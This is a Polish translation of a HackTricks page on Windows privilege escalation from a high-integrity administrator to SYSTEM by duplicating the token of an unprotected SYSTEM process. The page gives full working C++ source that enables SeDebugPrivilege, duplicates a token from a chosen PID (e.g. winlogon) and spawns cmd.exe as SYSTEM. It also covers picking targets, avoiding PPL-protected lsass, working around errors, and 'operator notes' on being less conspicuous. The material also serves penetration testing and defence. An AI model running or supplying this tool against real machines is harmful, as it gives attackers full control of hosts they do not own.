# <span class="translation-source-anchor" id="seimpersonate-z-high-do-system"></span><span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate z wysokiego poziomu do SYSTEM

{{#include ../../banners/hacktricks-training.md}}

Ta strona opisuje **ręczny** sposób przejścia z **procesu administratora o wysokim poziomie integralności** do **`NT AUTHORITY\SYSTEM`** przez **otwarcie niezabezpieczonego procesu SYSTEM, zduplikowanie jego tokenu i uruchomienie procesu potomnego z tym tokenem**.

Jeśli masz tylko **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** , ale **nie możesz otworzyć odpowiedniego procesu SYSTEM**, metoda **Potato / potoku nazwanego** jest zazwyczaj bardziej niezawodna:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Jeśli zależy Ci nie tylko na `SYSTEM`, ale na **tokenie SYSTEM z jak największą liczbą uprawnień**, sprawdź również:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="szybka-analiza"></span><span class="translation-source-anchor" id="quick-triage"></span>Szybka weryfikacja

Zanim spróbujesz przejąć token, szybko sprawdź kontekst:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Praktyczne uwagi:

- Token administratora o **wysokim poziomie integralności** zwykle wystarcza, aby **włączyć `SeDebugPrivilege`** i otworzyć wiele niezabezpieczonych procesów SYSTEM.
- Wywołujący musi mieć **`CreateProcessWithTokenW` wymaga `SeImpersonatePrivilege`** . Jeśli to API zwróci błąd `1314`, po wcześniejszym zduplikowaniu podstawowego tokenu SYSTEM użyj `CreateProcessAsUserW`.
- W nowoczesnym systemie Windows **`lsass.exe` często nie jest dobrym celem** , ponieważ **ochrona LSA / PPL** blokuje dostęp nawet administratorom z uprawnieniem `SeDebugPrivilege`. Wybierz raczej **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** lub wczesny proces **`svchost.exe`** działający jako SYSTEM.
- Nie każdy proces SYSTEM ma równie użyteczny token. Jeśli uzyskasz SYSTEM, ale zauważysz brakujące uprawnienia, spróbuj użyć innego procesu SYSTEM, zamiast zakładać, że technika nie działa.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Starannie wybierz PID

Najłatwiej niezawodnie uzyskać taki efekt, **wybierając proces SYSTEM, którego lista DACL rzeczywiście pozwala administratorom odpytywać proces i duplikować jego token**.

Dobre procesy do wstępnego sprawdzenia:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- niektóre wczesne instancje `svchost.exe` działające jako SYSTEM

Domyślnie unikaj:

- `lsass.exe` na hostach, na których włączono **RunAsPPL / ochronę LSA**
- procesów chronionych lub wrażliwych z punktu widzenia bezpieczeństwa, które zwracają `Access denied` nawet po włączeniu `SeDebugPrivilege`

Procesy kandydujące oraz ich tokeny i listy ACL możesz sprawdzić za pomocą uruchomionego z podwyższonymi uprawnieniami programu **Process Explorer** lub **Process Hacker** .

### <span class="translation-source-anchor" id="code"></span>Kod

Poniższy kod pochodzi z [tego artykułu o tokenach dostępu](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Kod przyjmuje **identyfikator procesu jako argument** i uruchamia powłokę poleceń **jako użytkownik** tego procesu.<sup>[[3]](#references)</sup>\
Działając w procesie o wysokim poziomie integralności, możesz **podać PID procesu działającego jako System** (np. `winlogon`, `wininit`) i uruchomić `cmd.exe` jako SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="przydatne-uwagi-dotyczące-api--praw-dostępu"></span><span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Przydatne uwagi dotyczące API i praw dostępu

Przykład używa `MAXIMUM_ALLOWED`, ale w rzeczywistych operacjach warto pamiętać o minimalnych wymaganych uprawnieniach:

- `OpenProcessToken()` wymaga jedynie, aby **uchwyt procesu** został otwarty z uprawnieniem **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Aby użyć `CreateProcessWithTokenW()`, **uchwyt tokenu podstawowego** musi mieć uprawnienia **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` musi utworzyć **token podstawowy** (`TokenPrimary`), a nie tylko token personifikacji.
- Jeśli token SYSTEM został już użyty do personifikacji, a `CreateProcessWithTokenW()` nadal kończy się błędem `1314`, spróbuj zamiast tego użyć `CreateProcessAsUserW()`.

Oznacza to, że **otwieranie procesu docelowego z uprawnieniem `PROCESS_ALL_ACCESS` jest zwykle niepotrzebne i bardziej rzuca się w oczy** niż zażądanie tylko uprawnień potrzebnych do odczytania tokenu.

## <span class="translation-source-anchor" id="error"></span>Błąd

Czasami próba personifikacji konta System może się nie powieść i wyświetlić komunikat podobny do następującego:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Oznacza to, że nawet jeśli działasz na poziomie wysokiej integralności, **nie masz wystarczających uprawnień** do tego procesu lub tokenu.\
Sprawdźmy bieżące uprawnienia Administratorów do procesów `svchost.exe` za pomocą **Process Explorer** (możesz też użyć **Process Hacker**):

1. Wybierz proces `svchost.exe`
2. Kliknij prawym przyciskiem myszy --> Właściwości
3. Na karcie „Zabezpieczenia” kliknij przycisk „Uprawnienia” w prawym dolnym rogu
4. Kliknij „Zaawansowane”
5. Wybierz „Administratorzy” i kliknij „Edytuj”
6. Kliknij „Pokaż uprawnienia zaawansowane”

![Kod — błąd: 6. Kliknij „Pokaż uprawnienia zaawansowane”](<../../images/image (437).png>)

Poprzedni obraz zawiera wszystkie uprawnienia, jakie grupa „Administratorzy” ma do wybranego procesu (jak widać w przypadku `svchost.exe`, ma ona tylko uprawnienie „Wykonywanie zapytań”)

Zobaczmy uprawnienia grupy „Administratorzy” do `winlogon.exe`:

![Kod — błąd: Zobacz uprawnienia grupy „Administratorzy” do winlogon.exe](<../../images/image (1102).png>)

W tym procesie grupa „Administratorzy” może „Odczytywać pamięć” i „Odczytywać uprawnienia”, co prawdopodobnie pozwala jej personifikować token używany przez ten proces.

### <span class="translation-source-anchor" id="typowe-przyczyny-niepowodzeń"></span><span class="translation-source-anchor" id="common-failure-causes"></span>Najczęstsze przyczyny błędów

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: lista DACL procesu blokuje dostęp albo proces docelowy jest **chroniony/PPL**. Wybierz inny proces SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: uchwyt tokenu został otwarty bez wystarczających uprawnień albo lista DACL tokenu docelowego uniemożliwia jego duplikowanie.
- **`CreateProcessWithTokenW()` -> `1314`**: wywołujący nie ma obecnie włączonego uprawnienia **`SeImpersonatePrivilege`** . Spróbuj najpierw je włączyć lub użyj `CreateProcessAsUserW()` ze zduplikowanym tokenem podstawowym.
- **`CreateProcessWithTokenW()` -> `1326`** po wcześniejszych niepowodzeniach: często oznacza to po prostu, że wcześniejszy etap duplikowania tokenu lub podszywania się nie powiódł, więc nie ma użytecznego tokenu podstawowego do uruchomienia procesu potomnego.

## <span class="translation-source-anchor" id="uwagi-operatora"></span><span class="translation-source-anchor" id="operator-notes"></span>Uwagi dla operatora

- Ta technika sprawdza się świetnie, gdy masz już uprawnienia **lokalnego administratora i wysoki poziom integralności** i chcesz szybko, ręcznie uzyskać uprawnienia SYSTEM bez uruchamiania usługi ani używania łańcucha wymuszającego połączenie z nazwanym potokiem.
- W zahartowanych środowiskach Windows 11 / Server **ochrona LSA jest coraz powszechniejsza**, więc procedura zakładająca, że `lsass.exe` jest zawsze dostępny do odczytu, jest zawodna. **`winlogon.exe` / `wininit.exe` / `services.exe` to zwykle lepsze pierwsze wybory**.<sup>[[2]](#references)</sup>
- Jeśli działasz w kontekście **konta usługi** , a nie pulpitu administratora z podwyższonymi uprawnieniami, **rodzina Potato** zwykle lepiej się sprawdzi niż rozwiązanie opisane na tej stronie.



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Wykorzystanie tokenów systemu Windows do przejęcia kontroli nad usługą Active Directory bez dotykania LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Rozumienie tokenów procesów i ich nadużywanie — część II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
